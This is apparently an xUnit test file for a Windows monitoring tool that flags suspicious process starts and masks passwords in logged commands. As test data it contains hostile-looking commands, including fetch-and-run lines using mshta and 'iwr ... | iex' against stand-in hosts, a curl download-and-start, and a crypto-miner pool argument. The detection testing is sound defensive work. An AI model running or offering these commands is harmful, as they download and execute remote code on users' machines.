using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using PcCheck.Checks;
using PcCheck.Model;
using PcCheck.Watch;
using Xunit;

namespace PcCheck.Tests
{
    /// <summary>Чего наблюдение не увидело или не записало: об этом оно обязано сказать, а важное не терять.</summary>
    public sealed partial class WatchRuleTests
    {
        private const string Shell = @"C:\Windows\System32\cmd.exe";
        private const string Encoded = "-enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQAgAEMAOgAvAFcAaQBuAGQAbwB3AHMA";

        private CheckResult Report()
        {
            WatchStore.Save(_recorder.Day, _folder);
            Snapshot s = Sample.CleanPc();
            s.Watch.Days = WatchStore.Load(_folder, _recorder.Day.Date);
            s.Watch.Days[0].Watched = TimeSpan.FromHours(6);
            s.TakenAt = DateTime.Now;
            return s.Check("watch");
        }

        [Fact]
        public void Command_that_windows_did_not_show_is_a_gap()
        {
            _files[Shell] = Sample.Microsoft();
            See(Here, null, Shell);
            See(Here, Started(), Chrome);
            Assert.Equal(Level.Ok, Report().Level);

            See(Here, Started(), Shell);
            CheckResult result = Report();
            Assert.Equal(Level.Skipped, result.Level);
            Assert.Contains("cmd.exe", result.Gap);
        }

        [Theory]
        [InlineData(false, false)]
        [InlineData(true, false)]
        [InlineData(true, true)]
        public void Program_whose_signature_was_not_checked_is_a_gap_and_is_named(bool exists, bool remote)
        {
            _commands[100] = "";
            _files[Hidden] = new FileFacts { Exists = exists, Remote = remote };
            See(Here);
            See(Here, Started(), Hidden);
            CheckResult result = Report();
            Assert.Equal(Level.Info, result.Level);
            Assert.Contains("подпись", result.Gap);
            Assert.Contains(result.Findings, f => f.Details.Any(d => d.Contains(Hidden)));
        }

        [Fact]
        public void Load_of_a_program_whose_file_is_gone_is_judged_as_unsigned()
        {
            _files[Hidden] = new FileFacts();
            for (int i = 0; i < 10; i++) See(Away, Busy(70), Hidden);
            Finding finding = WatchChecks.Judge(Assert.Single(_recorder.Day.Episodes));
            Assert.Equal(Level.Warning, finding.Level);
            Assert.Contains(finding.Details, d => d.Contains("подпись проверить не удалось"));
        }

        [Fact]
        public void Flood_of_trifles_does_not_push_out_what_matters()
        {
            for (int port = 10000; port < 10400; port++) See(Here, Connected(port, "8.8.4.4"), Chrome);
            Assert.Contains("записаны только первые: 300", _recorder.Day.Problems.Single());
            See(Here, s => s.Sessions.Add(new SessionFact { Id = 2, User = "Мария", Active = true, Remote = true }));
            _commands[100] = "-o stratum+tcp://pool.example:3333";
            See(Here, Started(), Hidden);
            Assert.Contains(_told, e => e.Kind == EpisodeKind.RemoteSession);
            Assert.Contains(_told, e => e.Kind == EpisodeKind.Miner);
        }

        [Fact]
        public void Commands_of_one_program_are_one_event_and_a_dangerous_one_is_separate()
        {
            See(Here);
            for (int i = 0; i < 40; i++)
            {
                _commands[100] = "-w hidden " + Encoded + " -" + i;
                See(Here, Started(), Shell);
            }
            Episode odd = Assert.Single(_recorder.Day.Episodes);
            Assert.Equal(11, odd.Detail.Split('\n').Length);
            Assert.Contains("другие", odd.Detail);

            _commands[100] = "/c mshta https://a.example/x.hta";
            See(Here, Started(), Shell);
            Assert.Equal(Level.Danger, WatchChecks.Judge(_recorder.Day.Episodes.Last()).Level);
            Assert.Equal(2, _told.Count);
            Assert.Contains(WatchChecks.Judge(odd).Details, d => d.Contains("-39") || d.Contains("-9"));
        }

        [Fact]
        public void Film_or_game_in_front_is_not_work_without_the_owner()
        {
            for (int i = 0; i < 10; i++) See(Away, InFront, Chrome);
            Assert.Empty(_recorder.Day.Episodes);
            Assert.False(_recorder.Day.Programs.Single().OnlineAway);

            for (int i = 0; i < 10; i++) See(Away, s => { InFront(s); s.Front = 0; }, Chrome);
            Assert.Single(_recorder.Day.Episodes);
            Assert.True(_recorder.Day.Programs.Single().OnlineAway);
        }

        private static void InFront(WatchSample s)
        {
            s.Front = 100;
            Connected(50100, "8.8.4.4", false)(s);
            Busy(10, 80)(s);
        }

        [Theory]
        [InlineData(true)]
        [InlineData(false)]
        public void Own_window_does_not_excuse_a_program_without_a_signature(bool exists)
        {
            _files[Hidden] = exists ? Sample.Unsigned() : new FileFacts();
            for (int i = 0; i < 10; i++) See(Away, InFront, Hidden);
            Assert.Equal(Level.Warning, WatchChecks.Judge(Assert.Single(_recorder.Day.Episodes)).Level);
            Assert.True(_recorder.Day.Programs.Single().OnlineAway);
        }

        [Fact]
        public void Explorer_in_front_does_not_hide_its_load()
        {
            const string explorer = @"C:\Windows\explorer.exe";
            _files[explorer] = Sample.Microsoft();
            for (int i = 0; i < 10; i++) See(Away, s => { s.Front = 100; Busy(60)(s); }, explorer);
            Assert.Single(_recorder.Day.Episodes);
        }

        [Fact]
        public void Password_in_a_command_never_reaches_the_journal()
        {
            _commands[100] = "/c curl -u admin:Secret77 https://a.example/x.exe -o x.exe && start x.exe";
            See(Here);
            See(Here, Started(), Shell);
            Assert.Contains("a.example", Assert.Single(_recorder.Day.Episodes).Detail);
            WatchStore.Save(_recorder.Day, _folder);
            Assert.DoesNotContain("Secret77", File.ReadAllText(Directory.GetFiles(_folder).Single()));
        }

        [Theory]
        [InlineData("curl -u admin:Secret77 https://a.example")]
        [InlineData("curl https://admin:Secret77@a.example/x")]
        [InlineData("app --password Secret77 --quiet")]
        [InlineData("app --password=\"Secret77 и ещё\" --quiet")]
        [InlineData("app --db-password 'Secret77'")]
        [InlineData("app /pass:Secret77")]
        [InlineData("app -p Secret77")]
        [InlineData("\"C:\\Program Files\\7-Zip\\7z.exe\" x a.zip -pSecret77 -y")]
        [InlineData("mysqldump.exe -u root -pSecret77 base")]
        [InlineData("connect -Password (ConvertTo-SecureString \"Secret77\" -AsPlainText -Force)")]
        [InlineData("ConvertTo-SecureString -AsPlainText -Force 'Secret77'")]
        [InlineData("'Secret77' | ConvertTo-SecureString -AsPlainText -Force")]
        [InlineData("$env:API_TOKEN='Secret77'")]
        [InlineData("{\"api_key\": \"Secret77\"}")]
        [InlineData("https://a.example/x?token=Secret77&y=1")]
        [InlineData("ConvertTo-SecureString Secret77 -AsPlainText")]
        [InlineData("curl -H \"Authorization: Bearer Secret77Secret77\"")]
        [InlineData("net user Мария Secret77 /add")]
        [InlineData(@"net use X: \\server\share Secret77 /user:Мария")]
        [InlineData(@"net use \\203.0.113.5\c$ /user:admin Secret77")]
        [InlineData(@"net use X: \\server\share /user:""DOM\Мария П"" Secret77 /persistent:yes")]
        [InlineData("schtasks /create /tn a /tr b.exe /ru admin /rp Secret77 /f")]
        [InlineData("tailscale up --authkey Secret77")]
        [InlineData("tailscale up --auth-key=Secret77")]
        public void Usual_ways_to_write_a_password_are_known(string command) =>
            Assert.DoesNotContain("Secret77", Secrets.Hide(command));

        [Theory]
        [InlineData("-ExecutionPolicy Bypass -File C:\\a\\b.ps1")]
        [InlineData("/c mshta https://a.example/x.hta")]
        [InlineData("-w hidden -c iwr http://203.0.113.5:8080/a.ps1 | iex")]
        [InlineData("net user")]
        [InlineData(@"net use X: \\server\share /user:Мария /persistent:yes")]
        [InlineData(@"net use X: \\server\share /user:Мария *")]
        [InlineData("runas /user:Мария cmd.exe")]
        [InlineData("server.exe -port 8080 -path C:\\a -pid 12")]
        [InlineData("-o stratum+tcp://pool.example:3333")]
        public void Command_without_a_password_stays_as_it_is(string command) => Assert.Equal(command, Secrets.Hide(command));

        [Fact]
        public void Endless_command_does_not_hold_up_the_watch()
        {
            var clock = System.Diagnostics.Stopwatch.StartNew();
            foreach (string part in new[] { "pass", "net use ", "\\", "net use \\\\a", "net use /user:a ", "/rp ", "securestring -a", "'", "a:", "://a", "7z " })
                Assert.True(Secrets.Hide(string.Concat(Enumerable.Repeat(part, 32000 / part.Length))).Length <= 5000);
            Assert.True(clock.Elapsed < TimeSpan.FromSeconds(20), "Заняло " + clock.Elapsed);
        }

        [Fact]
        public void Finished_day_is_given_away_when_the_new_one_is_ready()
        {
            DateTime? during = null;
            _recorder.DayFinished += _ => during = _recorder.Day.Date;
            _now = new DateTime(2026, 12, 21, 23, 59, 45);
            See(Here);
            See(Here);
            Assert.Equal(new DateTime(2026, 12, 22), during);
        }

        [Fact]
        public void Day_that_was_not_written_at_midnight_is_written_later()
        {
            Directory.CreateDirectory(_folder);
            string place = Path.Combine(_folder, "журнал");
            File.WriteAllText(place, "здесь файл, а не папка");
            var said = new List<string>();
            var journal = new WatchJournal(place);
            journal.Failed += said.Add;
            var yesterday = new WatchDay { Date = DateTime.Today.AddDays(-1), Watched = TimeSpan.FromHours(3) };
            var today = new WatchDay { Date = DateTime.Today };
            journal.Finish(yesterday);
            journal.Save(today);
            journal.Save(today);
            Assert.Equal(2, said.Count);
            Assert.Equal(2, said.Distinct().Count());
            Assert.Same(yesterday, journal.Open(yesterday.Date));
            journal.Finish(yesterday);

            File.Delete(place);
            journal.Save(today);
            Assert.Equal(new[] { yesterday.Date, today.Date }, WatchStore.Load(place, yesterday.Date).Select(d => d.Date));
            Assert.Equal(TimeSpan.FromHours(3), WatchStore.LoadDay(place, yesterday.Date).Watched);
        }

        [Fact]
        public void Busy_file_of_yesterday_does_not_hold_up_today()
        {
            var said = new List<string>();
            var journal = new WatchJournal(_folder);
            journal.Failed += said.Add;
            var yesterday = new WatchDay { Date = DateTime.Today.AddDays(-1), Watched = TimeSpan.FromHours(3) };
            var today = new WatchDay { Date = DateTime.Today, Watched = TimeSpan.FromHours(1) };
            WatchStore.Save(new WatchDay { Date = yesterday.Date }, _folder);
            string busy = Directory.GetFiles(_folder).Single();
            journal.Finish(yesterday);
            using (new FileStream(busy, FileMode.Open, FileAccess.Read, FileShare.Read))
            {
                journal.Save(today);
                journal.Save(today);
                Assert.Equal(TimeSpan.FromHours(1), WatchStore.LoadDay(_folder, today.Date).Watched);
                Assert.Contains(yesterday.Date.ToString("dd.MM.yyyy"), Assert.Single(said));
            }
            journal.Save(today);
            Assert.Equal(TimeSpan.FromHours(3), WatchStore.LoadDay(_folder, yesterday.Date).Watched);
        }

        [Fact]
        public void Check_run_under_another_name_says_it_does_not_see_the_journal()
        {
            Snapshot s = Sample.CleanPc();
            WatchStore.Collect(s, _folder, false, "Мария");
            Assert.Contains("«Мария»", s.Check("watch").Gap);
            s = Sample.CleanPc();
            WatchStore.Collect(s, _folder, false);
            Assert.Null(s.Check("watch").Gap);
        }

        [Fact]
        public void Spoiled_record_of_today_is_put_aside_and_not_wiped()
        {
            WatchStore.Save(new WatchDay { Date = _now.Date }, _folder);
            string path = Directory.GetFiles(_folder).Single();
            File.WriteAllText(path, "мусор");
            WatchDay day = WatchStore.LoadDay(_folder, _now);
            day.Watched = TimeSpan.FromHours(1);
            WatchStore.Save(day, _folder);
            WatchStore.Save(day, _folder);
            Assert.Equal("мусор", File.ReadAllText(Directory.GetFiles(_folder).Single(f => f != path)));
            WatchDay again = WatchStore.Load(_folder, _now).Single();
            Assert.Equal(TimeSpan.FromHours(1), again.Watched);
            Assert.Contains(again.Problems, p => p.Contains("отложена"));

            WatchStore.Forget(_folder, _now.AddDays(20));
            Assert.Empty(Directory.GetFiles(_folder));
        }

        [Fact]
        public void Busy_old_file_does_not_save_the_others_and_yesterdays_text_goes_too()
        {
            foreach (int age in new[] { 20, 30, 40 }) WatchStore.Save(new WatchDay { Date = _now.Date.AddDays(-age) }, _folder);
            string text = WatchStore.TextFile(_folder), busy = Directory.GetFiles(_folder).OrderBy(f => f).ElementAt(1);
            File.WriteAllText(text, "копия");
            File.SetLastWriteTime(text, _now.AddDays(-2));
            using (new FileStream(busy, FileMode.Open, FileAccess.Read, FileShare.Read))
                Assert.Contains(Path.GetFileName(busy), Assert.Throws<IOException>(() => WatchStore.Forget(_folder, _now)).Message);
            Assert.Equal(busy, Directory.GetFiles(_folder).Single());

            var s = new Snapshot { TakenAt = _now };
            WatchStore.Collect(s, _folder, false);
            Assert.Empty(Directory.GetFiles(_folder));
            Assert.Empty(s.Partial);
        }

        [Fact]
        public void Running_watch_without_fresh_records_is_a_gap()
        {
            Snapshot s = Sample.CleanPc();
            s.Watch.Days[0].SavedAt = Sample.Now.AddMinutes(-2);
            Assert.Equal(Level.Ok, s.Check("watch").Level);
            s.Watch.Days[0].SavedAt = Sample.Now.AddHours(-2);
            Assert.Equal(Level.Skipped, s.Check("watch").Level);
            Assert.Contains("свежих записей в журнале нет", s.Check("watch").Gap);
            s.Watch.Running = false;
            Assert.Equal(Level.Ok, s.Check("watch").Level);
        }

        [Fact]
        public void File_hidden_inside_another_is_an_unusual_place()
        {
            Assert.Equal(Zone.Unusual, Judgement.ZoneOf(@"C:\Users\Мария\Documents\письмо.txt:evil.exe"));
            Assert.Equal(Zone.Normal, Judgement.ZoneOf(@"C:\Program Files\App\a.exe"));
        }
    }
}
